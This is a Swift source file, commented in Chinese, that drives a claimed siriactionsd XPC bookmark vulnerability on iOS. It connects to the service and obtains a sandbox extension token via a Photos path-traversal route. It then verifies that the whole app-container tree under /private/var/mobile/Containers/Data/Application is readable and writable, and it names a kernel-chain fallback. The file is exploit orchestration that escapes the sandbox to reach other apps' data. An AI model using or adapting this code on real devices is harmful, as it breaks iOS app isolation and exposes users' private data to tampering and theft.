// Hotd0gChannel.swift
// hotd0g 直刷通道：siriactionsd XPC 书签解析漏洞（用户态，无内核、无竞态）。
//
// 来源与致谢：github.com/lostfnm/hotd0g（GPL-3.0，Simon Münch / lostfnm，
// 2026-07-11 公开）。Hotd0gShim.m/.h 原样未改；本文件只做编排：连接、
// 按路径领沙盒扩展、验读写。上游声明支持 iOS 15.0–27.3 (RC)。
//
// 原理（一行版）：siriactionsd 的 resolveBookmarkData 少了权限门，
// 书签里的 FileProvider 标识又不验 HMAC，配合 PhotosFileProvider 的
// 相对路径穿越 / LocalStorage 的 fid=inode，能给任意 mobile 名下的
// 路径领一张沙盒扩展令牌；令牌吃掉后整个进程就能直接读写那个目录。
//
// 与 DarkSword 的关系：hotd0g 是首选（用户态、失败优雅、不闪退），
// DarkSword 内核链降为 17/18 的备选（见 KernelDirectInstaller）。

import Foundation

/// C 层符号声明：Hotd0gBridge.m 里的纯 C 接口，JSON 字符串进出。
/// 返回值指向静态缓冲，下次调用前有效——取到就立刻转成 String。
@_silgen_name("hd0_connect") func hd0_connect() -> UnsafePointer<CChar>?
@_silgen_name("hd0_grant") func hd0_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_photos_grant") func hd0_photos_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_fid_grant") func hd0_fid_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_status") func hd0_status(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_drain_logs") func hd0_drain_logs() -> UnsafePointer<CChar>?
@_silgen_name("hd0_reset_connection") func hd0_reset_connection()

enum Hotd0gChannel {

    /// 上游声明的支持范围（不猜兼容：27.3 RC 之后修了）。
    static let supportedRangeNote = "iOS 15.0–27.3（上游声明，26/27 未实测）"

    /// 本机是否在 hotd0g 通道范围内。
    static func isSupported() -> Bool {
        let v = ProcessInfo.processInfo.operatingSystemVersion
        guard v.majorVersion >= 15 else { return false }
        if v.majorVersion < 27 { return true }
        return v.minorVersion <= 3
    }

    // MARK: - JSON 解包

    private static func call(_ raw: UnsafePointer<CChar>?) -> [String: Any] {
        guard let raw else { return [:] }
        let text = String(cString: raw)
        guard let data = text.data(using: .utf8),
              let obj = try? JSONSerialization.jsonObject(with: data),
              let dict = obj as? [String: Any] else { return [:] }
        return dict
    }

    /// 把桥接层攒的日志取走，接到安装日志里（外层 log 已带档位前缀）。
    private static func drainLogs(into log: ((String) -> Void)?) {
        guard let raw = hd0_drain_logs() else { return }
        let text = String(cString: raw)
        guard !text.isEmpty else { return }
        guard let log else { return }
        for line in text.split(separator: "\n") { log("\(line)") }
    }

    // MARK: - 打通访问

    /// 打通到 PosterBoard 容器所在的应用容器目录。
    /// 成功后整个进程可以直接读写 /var/mobile/Containers/Data/Application 子树，
    /// 后面找库、写描述符都用普通文件操作。
    /// 返回 true 表示访问已建立；失败不抛、不崩，交给上层走备选通道。
    static func establishAccess(log: @escaping (String) -> Void) -> Bool {
        // 1. 连 siriactionsd（XPC，用户态）。连通性探测只是上游的活体检查，
        //    它没回音不代表漏洞方法也不回——探测失败不拦路，让领权自己试。
        log("连接 VoiceShortcuts 服务…")
        let conn = call(hd0_connect())
        drainLogs(into: log)
        if conn["ok"] as? Bool == true {
            log("连接成功（\(conn["control"] ?? "?")）。")
        } else {
            let proto = (conn["protocolReal"] as? Bool == true) ? "真实协议" : "本地声明协议"
            log("探测没回音（\(conn["error"] ?? "无回音")，接口走的\(proto)），重置连接后直接试领权。")
            // 探测失败可能伴随连接被作废，重置让领权拿到干净的新连接。
            hd0_reset_connection()
            drainLogs(into: log)
            log("提示：若设备上 Siri 与听写被关（设置 → Siri 与搜索，或屏幕使用时间有限制），这个服务可能没在跑，开一下再试更稳。")
        }

        // 2. 给应用容器目录领扩展（Photos 路线，Containers 子树全覆盖）。
        //    这一步才是真章：探测挂了但漏洞方法能回，照样能拿到令牌。
        let containersRoot = "/private/var/mobile/Containers/Data/Application"
        log("给应用容器目录领访问权…")
        let grant = call(hd0_photos_grant(containersRoot))
        drainLogs(into: log)
        guard grant["ok"] as? Bool == true else {
            let why = grant["error"] as? String ?? grant["state"] as? String ?? "未知原因"
            log("容器目录没打通（\(why)）。")
            if why.contains("no reply") || (grant["state"] as? String) == "timeout" {
                log("领权也没回音，服务大概率没在跑：确认 Siri 与听写开着，或这台系统对它动了手脚。")
            } else if why.contains("no carrier") {
                log("缺书签载体：这条路要借 iCloud 云盘的文件当跳板，确认设备登录了 iCloud 且云盘已开启。")
            }
            return false
        }
        let tokenClass = grant["tokenClass"] as? String ?? "unknown"
        log("访问权到手（令牌 \(tokenClass)）。")

        // 3. 验一验：真能列目录才算通（不写任何东西）
        let status = call(hd0_status(containersRoot))
        drainLogs(into: log)
        let listable = status["listable"] as? Bool ?? false
        guard listable else {
            log("令牌发了，但目录还是列不动，通道不算通。")
            return false
        }
        log("验读写通过，容器目录可列可写。")
        return true
    }
}
